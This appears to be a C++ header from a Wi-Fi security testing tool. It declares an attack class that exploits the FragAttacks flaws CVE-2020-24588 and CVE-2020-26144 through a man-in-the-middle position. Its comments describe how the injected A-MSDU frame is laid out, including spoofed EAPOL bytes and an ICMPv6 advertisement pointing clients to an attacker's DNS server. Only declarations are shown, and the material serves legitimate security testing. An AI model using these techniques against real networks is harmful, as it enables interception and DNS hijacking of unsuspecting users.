#pragma once
#include <chrono>
#include <tins/tins.h>
#include "attacks/mc_mitm/mc_mitm.h"
#include "config/RunStatus.h"
#include "net_parser/mac_addr.h"
namespace wpa3_tester::amsdu {
class AmsduAttack : public McMitm {
public:
    // watch_inner_size > 0 -> enable CVE-2020-24588 mode
    // inner size = raw frame size minus RadioTap header length
    // compute with amsdu_server.py --print-inner-size
    size_t watch_inner_size = 0;
    // inject_eapol_amsdu -> enable CVE-2020-26144 mode (fires once after GotMitm)
    bool inject_eapol_amsdu = false;
    // IPv6 address of malicious DNS server embedded in ICMPv6 RDNSS option
    // e.g. "::ffff:192.168.1.100" for attacker's IPv4 mapped to IPv6
    std::string attacker_dns_v6 = "::1";
    // CVE-2020-24588: if set, auto-send trigger packet after GotMitm + auto-compute watch_inner_size
    std::string victim_ip    = "";
    int         trigger_count = 3;
    // Delay (ms) between GotMitm and the injection/trigger. Gives capture
    // observers (tshark) time to start so the flipped frame and the client's
    // reaction can be captured. 0 = fire immediately.
    int hook_delay_ms = 0;
    using McMitm::McMitm;
    void run(RunStatus &rs, int timeout_sec);
    void handle_rx_real_chan(const std::unique_ptr<Tins::PDU> &pdu, const frame_raw_t &raw);
    void handle_rx_rogue_chan(const std::unique_ptr<Tins::PDU> &pdu, const frame_raw_t &raw);
    // called by hooks after GotMitm
    void schedule_hooks();
    void inject_amsdu_26144();
    void send_trigger_24588();
private:
    void process_pending_hooks();
    void fire_hooks();
    bool hooks_pending_ = false;
    std::chrono::steady_clock::time_point hooks_deadline_{};
    bool cve24588_flipped_ = false;
    bool cve26144_injected_ = false;
    // --- CVE-2020-24588 helpers ---
    [[nodiscard]] bool is_trigger_frame(const frame_raw_t &raw) const;
    static void flip_amsdu_bit(frame_raw_t &raw);
    [[nodiscard]] size_t compute_watch_inner_size() const;
    static uint16_t ip_checksum(const uint8_t *buf, size_t len);
    // --- CVE-2020-26144 helpers ---
    // Build complete A-MSDU frame payload:
    //   subframe1: EAPOL-looking header (first 8 bytes = AA AA 03 00 00 00 88 8E)
    //   subframe2: LLC/SNAP(IPv6) + IPv6 + ICMPv6 RA + RDNSS(attacker_dns_v6)
    [[nodiscard]] std::vector<uint8_t> build_amsdu_payload() const;
    // Build ICMPv6 RA + RDNSS option bytes (without IPv6 header).
    // Checksum is computed over pseudo-header.
    static std::vector<uint8_t> build_icmpv6_ra(
        const Tins::IPv6Address &src,
        const Tins::IPv6Address &dst,
        const Tins::IPv6Address &dns);
    // Build A-MSDU subframe:  dest(6) + src(6) + length(2) + data + padding
    static std::vector<uint8_t> build_subframe(
        const MacAddr &dst,
        const MacAddr &src,
        const std::vector<uint8_t> &data,
        bool last);
};
}
